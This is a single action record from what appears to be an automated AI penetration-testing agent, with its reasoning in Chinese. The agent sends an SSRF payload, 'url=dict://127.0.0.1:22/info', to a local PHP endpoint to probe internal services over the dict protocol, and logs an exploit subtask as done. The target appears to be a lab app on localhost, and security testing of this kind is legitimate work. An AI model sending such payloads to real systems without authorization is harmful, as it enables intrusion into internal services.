# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 完成剩余dict/gopher协议SSRF测试以关闭当前子任务

## Params

```json
{"@action":"directly_call_tool","directly_call_expectations":"~3s, 预期返回 Invalid port 或协议不支持提示","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"https":"auto","method":"POST","post-params":"url=dict://127.0.0.1:22/info","redirect-times":3,"show-request":"yes","timeout":10,"url":"http://127.0.0.1:8081/sku_url.php"},"human_readable_thought":"完成剩余dict/gopher协议SSRF测试以关闭当前子任务","identifier":"ssrf_dict_gopher_test","next_movements":[{"id":"vuln_exploit","op":"done"},{"id":"locate_search_func","op":"skip"},{"id":"recon_basic_info","op":"skip"}]}
```

